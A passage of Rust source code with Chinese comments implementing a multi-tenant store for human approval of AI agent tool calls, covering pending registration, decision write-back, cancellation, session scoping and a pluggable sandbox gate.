        if !t.waiting.contains_key(&req.request_id) && t.waiting.len() >= WAITING_CAP {
            // 模型可见文案英文口径（登记项 5）：本 Err 经确认桥回填进模型上下文
            return Err(AppError::Invalid(format!(
                "Approval waiting table full (cap {WAITING_CAP}); registration rejected"
            )));
        }
        // 已决条目保留（C2③）：同 (tenant, call_id) 的旧条目已写 decided（用户已
        // 回填、桥/工具尚未 take 走）时，同 call_id 的新登记直接放弃——resume 重入
        // /桥重试场景的 upsert 不得物理删除已回填未消费的决定（早到回填丢失缺陷）
        let key = (req.tenant_id, req.function_call_id.clone());
        if let Some(old_id) = t.by_call.get(&key)
            && t.waiting
                .get(old_id)
                .is_some_and(|slot| slot.decided.is_some())
        {
            return Ok(());
        }
        // upsert 幂等：同 (tenant_id, call_id) 重登记先清旧索引（request_id 变化时旧
        // 条目被新条目取代，桥重试/恢复场景不产生第二条；已决旧条目已被上方保留分支
        // 拦截，此处清掉的只剩未决条目）
        if let Some(old) = t
            .by_call
            .insert(
                (req.tenant_id, req.function_call_id.clone()),
                req.request_id,
            )
            .filter(|old| *old != req.request_id)
        {
            t.waiting.remove(&old);
        }
        t.waiting
            .entry(req.request_id)
            .and_modify(|slot| {
                slot.req = req.clone();
                slot.decided = None;
            })
            .or_insert_with(|| WaitSlot {
                req,
                decided: None,
                answer_tx: None,
            });
        Ok(())
    }

    async fn list_pending(
        &self,
        tenant_id: Uuid,
        session_id: Option<Uuid>,
    ) -> AppResult<Vec<ApprovalRequest>> {
        let t = self.inner.tables.lock().map_err(|_| lock_err())?;
        Ok(t.waiting
            .values()
            .map(|s| &s.req)
            .filter(|r| {
                r.tenant_id == tenant_id && session_id.is_none_or(|sid| r.session_id == sid)
            })
            .cloned()
            .collect())
    }

    async fn take_decision(&self, function_call_id: &str) -> AppResult<Option<ApprovalDecision>> {
        let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
        // trait 签名只带 call_id，按实例租户组键取（与登记侧 req.tenant_id 一致：
        // 实例单租户构造，for_session 视图 record_pending 亦强制归属同一租户）
        let key = (self.inner.tenant_id, function_call_id.to_string());
        let req_id = t.by_call.get(&key).copied();
        Ok(req_id
            .and_then(|id| t.waiting.get_mut(&id))
            .and_then(|s| s.decided.take()))
    }

    /// REST 回填：写 decided（不立即移除——审批桥轮询 take_decision 取走后等待项仍在，
    /// run 结束随 cancel_pending/等待表清理）；false=等待项已消失（run 已结束）或决定
    /// 已被取走，调用方落 4101 幂等丢弃（§4.1 竞态处理）。写成功时经双视图联动桥
    /// 镜像 adk 视图（同锁窗口原子——恢复扫描命中的修复点，见 mirror_to_adk_view）。
    async fn decide(&self, request_id: Uuid, decision: ApprovalDecision) -> AppResult<bool> {
        let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
        let hit_call_id = match t.waiting.get_mut(&request_id) {
            Some(slot) if slot.decided.is_none() => {
                slot.decided = Some(decision.clone());
                Some(slot.req.function_call_id.clone())
            }
            _ => None,
        };
        Ok(match hit_call_id {
            // 写成功才镜像（同锁窗口；call_id 反查 adk_pending，未命中只写窄视图）
            Some(call_id) => {
                mirror_to_adk_view(&mut t, &call_id, &decision);
                true
            }
            None => false,
        })
    }

    /// 按 call_id 写回决定（终审 F1：前端以 SSE functionCallId 寻址的真实放行入口）——
    /// by_call 索引查 pending → 写 decided，单锁内原子（与 take_decision/cancel_pending/
    /// decide 同锁，三方竞态收口）；false=查无（run 已结束）或已决（决定已被取走）。
    /// 写成功时经双视图联动桥镜像 adk 视图（同锁窗口原子——无人值守恢复轮重派的
    /// 修复点，见 mirror_to_adk_view）。
    async fn decide_by_call(
        &self,
        function_call_id: &str,
        decision: ApprovalDecision,
    ) -> AppResult<bool> {
        let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
        // 与 take_decision 同款租户组键（实例单租户构造，登记侧强制归属同一租户）
        let key = (self.inner.tenant_id, function_call_id.to_string());
        let req_id = t.by_call.get(&key).copied();
        let hit = req_id
            .and_then(|id| t.waiting.get_mut(&id))
            .filter(|s| s.decided.is_none())
            .map(|s| {
                s.decided = Some(decision.clone());
                true
            })
            .unwrap_or(false);
        if hit {
            mirror_to_adk_view(&mut t, function_call_id, &decision);
        }
        Ok(hit)
    }

    async fn pending_count(&self, tenant_id: Uuid) -> AppResult<u64> {
        let t = self.inner.tables.lock().map_err(|_| lock_err())?;
        Ok(t.waiting
            .values()
            .filter(|s| s.req.tenant_id == tenant_id)
            .count() as u64)
    }

    /// run 结束/桥超时后清理 pending（防脏数据滞留）；与 take_decision 同锁原子——
    /// cancel 生效后桥必取不到已清理项的决定（迟到 decide 落 false 幂等回执）。
    async fn cancel_pending(&self, function_call_id: &str) -> AppResult<bool> {
        let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
        // 与 take_decision 同款租户组键（trait 签名只带 call_id）
        let key = (self.inner.tenant_id, function_call_id.to_string());
        let Some(req_id) = t.by_call.remove(&key) else {
            return Ok(false);
        };
        // 关闭 ask 文本通道（drop sender → wait_answer 收 Closed）
        let removed = t.waiting.remove(&req_id).is_some();
        Ok(removed)
    }

    /// 等待项归属查询（Task 13 端点过滤事实源）：登记时已强制归属本实例租户。
    async fn ownership(&self, request_id: Uuid) -> AppResult<Option<(Uuid, Uuid, Uuid)>> {
        let t = self.inner.tables.lock().map_err(|_| lock_err())?;
        Ok(t.waiting
            .get(&request_id)
            .map(|s| (s.req.tenant_id, s.req.owner_user_id, s.req.session_id)))
    }

    /// 归属查询的 call 键形态（终审 F1：approve 双寻址过滤先走此路）。
    async fn ownership_by_call(
        &self,
        function_call_id: &str,
    ) -> AppResult<Option<(Uuid, Uuid, Uuid)>> {
        let t = self.inner.tables.lock().map_err(|_| lock_err())?;
        let key = (self.inner.tenant_id, function_call_id.to_string());
        Ok(t.by_call
            .get(&key)
            .and_then(|id| t.waiting.get(id))
            .map(|s| (s.req.tenant_id, s.req.owner_user_id, s.req.session_id)))
    }

    /// 原生收件箱提交（工具内确认停靠 → ApprovalService.submit_call）：服务装配
    /// 时停靠调用进收件箱（REST decide 走原生决策入口、决策落宽视图 store、apply
    /// 自动唤醒停靠的 durable run）；未装配返回 false（调用方照常走窄面，行为
    /// 与原生化之前一致）。
    async fn submit_inbox(&self, call: adk_core::ApprovalCall) -> AppResult<bool> {
        let Some(service) = self.approval_service() else {
            return Ok(false);
        };
        service
            .submit_call(call)
            .await
            .map(|_| true)
            .map_err(|e| AppError::Internal(format!("native approval submit failed: {e}")))
    }

    /// 原生服务视图（attended RunConfig 装配面）。
    fn native_service(&self) -> Option<Arc<dyn adk_core::ApprovalService>> {
        self.approval_service()
    }
}

/// 等待表 TTL 惰性回收：created_at 超过 WAITING_TTL_SECS 的条目连同 by_call 索引
/// 一并移除（ask 文本通道随 sender drop 关闭）。锁内调用（record_pending 持锁期）。
fn expire_stale(t: &mut Tables) {
    let now = chrono::Utc::now().timestamp();
    let stale: Vec<Uuid> = t
        .waiting
        .iter()
        .filter(|(_, s)| now - s.req.created_at.timestamp() > WAITING_TTL_SECS)
        .map(|(id, _)| *id)
        .collect();
    for id in stale {
        t.waiting.remove(&id);
    }
    t.by_call.retain(|_, id| t.waiting.contains_key(id));
}

/// 双视图联动桥（goal P2 Task 1）：窄决定镜像到 adk 视图。
///
/// 缺口实证（计划上游契约快照 ⑤）：REST 窄决定此前只写窄视图，框架恢复扫描
/// `confirmation_decision_available` → adk `has_decision`（默认实现 = 指纹不在
/// adk pending 中）对已决指纹恒 false（pending 残留）→ 恢复轮永不重派——停靠轮
/// 经 REST 决定后卡死在"空转一轮 + 永久停靠"。
///
/// 语义：以 `function_call_id` 反查 `adk_pending` 条目（同 Tables 内条目定位，
/// 键形态 request_id/call_id 与 scope+fingerprint 不同型，不互转、只定位）→
/// 命中则 `adk_decisions[(scope, fingerprint)] = ToolApproval`（answer 文本 /
/// Deny reason 经 `message` 承载——adk 侧"代替调用结果的回应"）+ 清 adk pending
/// （decide 清 pending 的 trait 语义两视图一致，恢复扫描转真阳性命中）；反查
/// 未命中（adk 视图无此 hold——纯桥接登记形态）只写窄视图不误镜像。
///
/// 原子性：Tables 单 Mutex——镜像与窄写在同一锁窗口内完成，无跨锁一致性窗口。
/// 锁内调用（decide/decide_by_call 持锁期）。
///
/// 前提：`function_call_id` 在 `adk_pending` 内唯一（UUID 键——一次调用一挂起，
/// 反查取首项 `find` 即准；重复同键挂起形态不存在，框架 call_id 生成即唯一）。
fn mirror_to_adk_view(t: &mut Tables, function_call_id: &str, decision: &ApprovalDecision) {
    let found = t
        .adk_pending
        .iter()
        .find(|(_, slot)| slot.request.function_call_id.as_deref() == Some(function_call_id))
        .map(|(key, _)| key.clone());
    let Some(key) = found else {
        return;
    };
    t.adk_pending.remove(&key);
    let approval = match decision {
        ApprovalDecision::Approve { answer } => {
            let mut approval = adk_core::ToolApproval::approve();
            // answer=None（纯批准）不带 message；Some 经 message 承载答案文本
            if let Some(text) = answer {
                approval = approval.with_message(text.clone());
            }
            approval
        }
        ApprovalDecision::Deny { reason } => {
            adk_core::ToolApproval::deny().with_message(reason.clone())
        }
    };
    t.adk_decisions.insert(key, approval);
}

/// 绑定会话/用户上下文的窄接口视图（for_session 产出）：与主实例共享等待表，
/// 列举/回填收敛到本会话。user_id 为视图上下文（契约 C 请求体无 user 维度，
/// V1 不参与过滤，登记 deviations）。
struct SessionScopedStore {
    inner: Arc<Inner>,
    session_id: Uuid,
    /// 视图上下文保留位（契约 C 请求体无 user 维度，V1 不参与过滤——Task 13 装配层
    /// 接 approval_rules 的 user 级规则匹配时启用）。
    #[allow(dead_code)]
    user_id: Uuid,
}

#[async_trait::async_trait]
impl ApprovalStore for SessionScopedStore {
    async fn record_pending(&self, mut req: ApprovalRequest) -> AppResult<()> {
        // 视图强制归属：桥侧 ctx 与视图绑定一致，双写收敛防串会话
        req.tenant_id = self.inner.tenant_id;
        req.session_id = self.session_id;
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        gate.record_pending(req).await
    }

    async fn list_pending(
        &self,
        _tenant_id: Uuid,
        _session_id: Option<Uuid>,
    ) -> AppResult<Vec<ApprovalRequest>> {
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        gate.list_pending(self.inner.tenant_id, Some(self.session_id))
            .await
    }

    async fn take_decision(&self, function_call_id: &str) -> AppResult<Option<ApprovalDecision>> {
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        gate.take_decision(function_call_id).await
    }

    async fn decide(&self, request_id: Uuid, decision: ApprovalDecision) -> AppResult<bool> {
        // 跨会话回填拒绝与写 decided 收在同一把锁内——两段锁之间条目可能被 cancel/
        // 重登记改属（TOCTOU），单锁原子判定；false → 4101 幂等丢弃。
        // 写成功时经双视图联动桥镜像 adk 视图（同锁窗口，见 mirror_to_adk_view）
        let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
        let hit_call_id = match t.waiting.get_mut(&request_id) {
            Some(slot) if slot.decided.is_none() && slot.req.session_id == self.session_id => {
                slot.decided = Some(decision.clone());
                Some(slot.req.function_call_id.clone())
            }
            _ => None,
        };
        Ok(match hit_call_id {
            Some(call_id) => {
                mirror_to_adk_view(&mut t, &call_id, &decision);
                true
            }
            None => false,
        })
    }

    /// 会话视图的 call 键回填（终审 F1）：与上方 decide 同款单锁原子形态——
    /// by_call 索引寻址 + 跨会话拒绝收在同一把锁内。写成功时经双视图联动桥
    /// 镜像 adk 视图（同锁窗口，见 mirror_to_adk_view）。
    async fn decide_by_call(
        &self,
        function_call_id: &str,
        decision: ApprovalDecision,
    ) -> AppResult<bool> {
        let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
        let key = (self.inner.tenant_id, function_call_id.to_string());
        let req_id = t.by_call.get(&key).copied();
        let hit = req_id
            .and_then(|id| t.waiting.get_mut(&id))
            .filter(|s| s.decided.is_none() && s.req.session_id == self.session_id)
            .map(|s| {
                s.decided = Some(decision.clone());
                true
            })
            .unwrap_or(false);
        if hit {
            mirror_to_adk_view(&mut t, function_call_id, &decision);
        }
        Ok(hit)
    }

    async fn pending_count(&self, tenant_id: Uuid) -> AppResult<u64> {
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        gate.pending_count(tenant_id).await
    }

    async fn cancel_pending(&self, function_call_id: &str) -> AppResult<bool> {
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        gate.cancel_pending(function_call_id).await
    }

    /// 会话视图归属查询：主实现三元组直接返回（session 维度一致性由视图自身
    /// decide 过滤兜底；此处不过滤 session，便于端点以 4101 语义统一判异）。
    async fn ownership(&self, request_id: Uuid) -> AppResult<Option<(Uuid, Uuid, Uuid)>> {
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        gate.ownership(request_id).await
    }

    /// 会话视图归属查询的 call 键形态：主实现直接返回（口径同 ownership——
    /// 不过滤 session，端点以 4101 语义统一判异）。
    async fn ownership_by_call(
        &self,
        function_call_id: &str,
    ) -> AppResult<Option<(Uuid, Uuid, Uuid)>> {
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        gate.ownership_by_call(function_call_id).await
    }

    /// 原生收件箱提交（主实现薄转发——视图与主实例共享 service 与收件箱）。
    async fn submit_inbox(&self, call: adk_core::ApprovalCall) -> AppResult<bool> {
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        tools::ApprovalStore::submit_inbox(&gate, call).await
    }
}

/// 宽接口 adk_core::ApprovalStore（governance.rs:1040，11 个必需方法 + 3 个默认方法）
/// 转发实现：pending/decide/take_decision 审批链路经同一 Tables 的 adk 侧视图（键形态
/// scope+fingerprint 与窄接口 request_id 不同型，无法无损互转——登记 deviations，双视图
/// 由联动桥 mirror_to_adk_view 条目定位桥接）；has_decision/record_pending_keyed 沿
/// trait 默认实现，take_approval override（返回完整 ToolApproval 含 message——默认
/// wrap take_decision 丢 message，镜像桥写入的 ask 文本/Deny reason 依赖 message
/// 到达 governed path，分叉预防）；delegation 三方法 V1 无操作（跨节点委托仲裁延后，
/// 登记 deviations）。装入 RunnerConfig.approval_store 由计划 3 agent 域接线。
#[async_trait::async_trait]
impl adk_core::ApprovalStore for ApprovalGateImpl {
    /// 登记等待决定：同 (scope, fingerprint) 重复登记保留原 requested_at。
    async fn record_pending(
        &self,
        scope: &adk_core::ApprovalScope,
        request: &adk_core::ToolConfirmationRequest,
    ) -> adk_core::Result<()> {
        let key = (scope.clone(), request.fingerprint());
        let mut t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        t.adk_pending.entry(key).or_insert_with(|| AdkSlot {
            request: request.clone(),
            requested_at: chrono::Utc::now(),
        });
        Ok(())
    }

    /// 列 scope 内等待项，oldest first。
    async fn pending(
        &self,
        scope: &adk_core::ApprovalScope,
    ) -> adk_core::Result<Vec<adk_core::PendingApproval>> {
        let t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        let mut rows: Vec<adk_core::PendingApproval> = t
            .adk_pending
            .iter()
            .filter(|((s, _), _)| s == scope)
            .map(|((_, fp), slot)| adk_core::PendingApproval {
                fingerprint: fp.clone(),
                request: slot.request.clone(),
                requested_at: slot.requested_at,
            })
            .collect();
        rows.sort_by_key(|p| p.requested_at);
        Ok(rows)
    }

    /// 记录决定并清除 pending 条目（trait 语义：decide 清 pending，has_decision 默认
    /// 实现据此工作）。
    async fn decide(
        &self,
        scope: &adk_core::ApprovalScope,
        fingerprint: &str,
        approval: adk_core::ToolApproval,
    ) -> adk_core::Result<()> {
        let key = (scope.clone(), fingerprint.to_string());
        let mut t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        t.adk_pending.remove(&key);
        t.adk_decisions.insert(key, approval);
        Ok(())
    }

    /// 取走 live 决定——完整 ToolApproval（含 message/edited_args）。本方法是
    /// take_approval override 的实现本体；take_decision 基于它回裸 decision。
    /// is_live 过滤原样保留（过期决定丢弃报 None）。镜像桥写入的 ask 答案文本 /
    /// Deny reason 经 message 到达 governed path（ToolApproval.message 语义 =
    /// "a response that stands in for the call's result"）。
    async fn take_approval(
        &self,
        scope: &adk_core::ApprovalScope,
        fingerprint: &str,
    ) -> adk_core::Result<Option<adk_core::ToolApproval>> {
        let key = (scope.clone(), fingerprint.to_string());
        let mut t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        let now = chrono::Utc::now();
        Ok(t.adk_decisions
            .remove(&key)
            .filter(|approval| approval.is_live(now)))
    }

    /// 取走 live 决定的裸形态（消费语义）；过期决定丢弃报 None。基于 take_approval
    /// 取完整条目后只回 decision（单源取回，不重复实现 is_live 过滤）。
    ///
    /// has_decision 沿 trait 默认实现（指纹不在 pending 即报有决定）——框架注释
    /// "Override it when the store can answer exactly"：本 store 的窄面单轨形态
    /// （工具内确认停靠在服务未装配时不写宽 pending，决定只落窄等待表）无法从宽
    /// 视图精确回答，精确 override 会让恢复扫描（confirmation_decision_available）
    /// 对纯窄形态恒 false → 恢复轮永不重派（goal 集成测试实证）。默认推断在原生
    /// 主链同样正确：原生 decide 清 pending 写 decisions → true；未决 pending 在
    /// → false。过期决定残留的误报（重派取空再停靠一轮）自愈，与原生化前一致。
    async fn take_decision(
        &self,
        scope: &adk_core::ApprovalScope,
        fingerprint: &str,
    ) -> adk_core::Result<Option<adk_core::ToolConfirmationDecision>> {
        Ok(self
            .take_approval(scope, fingerprint)
            .await?
            .map(|approval| approval.decision))
    }

    /// ApprovalService 请求面：同 id 幂等创建，返回已存值。
    async fn create_request(
        &self,
        request: &adk_core::ApprovalRequest,
    ) -> adk_core::Result<adk_core::ApprovalRequest> {
        let mut t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        Ok(t.requests
            .entry(request.id.clone())
            .or_insert_with(|| request.clone())
            .clone())
    }

    async fn get_request(&self, id: &str) -> adk_core::Result<Option<adk_core::ApprovalRequest>> {
        let t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        Ok(t.requests.get(id).cloned())
    }

    /// CAS 替换：存储版本等于 expected_version 才替换；缺失/版本不符写 nothing 返回 false。
    async fn replace_request(
        &self,
        request: &adk_core::ApprovalRequest,
        expected_version: u64,
    ) -> adk_core::Result<bool> {
        let mut t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        match t.requests.get(&request.id) {
            Some(stored) if stored.version == expected_version => {
                t.requests.insert(request.id.clone(), request.clone());
                Ok(true)
            }
            _ => Ok(false),
        }
    }

    /// 列举请求面：states/open_only/app/user/session 过滤，(created_at, id) 升序，
    /// after 游标，limit 截断。
    async fn list_requests(
        &self,
        query: &adk_core::ApprovalRequestQuery,
    ) -> adk_core::Result<Vec<adk_core::ApprovalRequest>> {
        let t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        let mut rows: Vec<adk_core::ApprovalRequest> = t
            .requests
            .values()
            .filter(|r| {
                (query.states.is_empty() || query.states.contains(&r.state))
                    && (!query.open_only || r.is_open())
                    && query
                        .app_name
                        .as_ref()
                        .is_none_or(|a| *a == r.scope.app_name)
                    && query.user_id.as_ref().is_none_or(|u| *u == r.scope.user_id)
                    && query
                        .session_id
                        .as_ref()
                        .is_none_or(|s| *s == r.scope.session_id)
                    && query.after.as_ref().is_none_or(|c| c.precedes(r))
            })
            .cloned()
            .collect();
        rows.sort_by(|a, b| (&a.created_at, &a.id).cmp(&(&b.created_at, &b.id)));
        rows.truncate(query.limit);
        Ok(rows)
    }

    /// V1 无操作（登记 deviations：跨节点委托仲裁延后）。
    async fn put_delegation(
        &self,
        _delegation: &adk_core::ApprovalDelegation,
    ) -> adk_core::Result<()> {
        Ok(())
    }

    /// V1 返回空集。
    async fn delegations_to(
        &self,
        _to: &adk_core::principal::SubjectRef,
    ) -> adk_core::Result<Vec<adk_core::ApprovalDelegation>> {
        Ok(Vec::new())
    }

    /// V1 恒 false（无可删项）。
    async fn delete_delegation(&self, _id: &str) -> adk_core::Result<bool> {
        Ok(false)
    }
}

/// 沙箱调度接入点（接口反转，同 audit 模式）：默认编译（无注入时）恒 false——
/// 装配层（Task 13）以 `sandbox` feature 开启的实现经 [`set_sandbox_gate`] 替换，
/// 保持 approval 对 sandbox 的弱依赖。
mod sandbox_gate {
    use super::SANDBOX_GATE;

    pub fn can_sandbox(tool: &str, cmd: &str) -> bool {
        SANDBOX_GATE
            .get()
            .map(|g| g.can_sandbox(tool, cmd))
            .unwrap_or(false)
    }
}

/// 沙箱调度 gate 窄接口：白名单直判准入（实现方须完成复合命令先验与后端真沙箱
/// 判定——无 shell 元字符的单条命令 + 白名单命中 + wrap 产出 sandboxed=true 才可
/// 直判 Allow；Windows 占位 sandboxed=false 不得与白名单直放同时放开，ledger ⑥）。
pub trait SandboxGate: Send + Sync {
    fn can_sandbox(&self, tool: &str, cmd: &str) -> bool;
}

static SANDBOX_GATE: OnceLock<Arc<dyn SandboxGate>> = OnceLock::new();

/// 装配期注入（Task 13 server-core，feature "sandbox"）：进程级单例，重复装配幂等
/// 忽略（gate 无状态——同进程测试多次 serve 的合法场景；一次进程只该有一份判定面）。
pub fn set_sandbox_gate(gate: Arc<dyn SandboxGate>) -> AppResult<()> {
    SANDBOX_GATE.get_or_init(move || gate);
    Ok(())
}
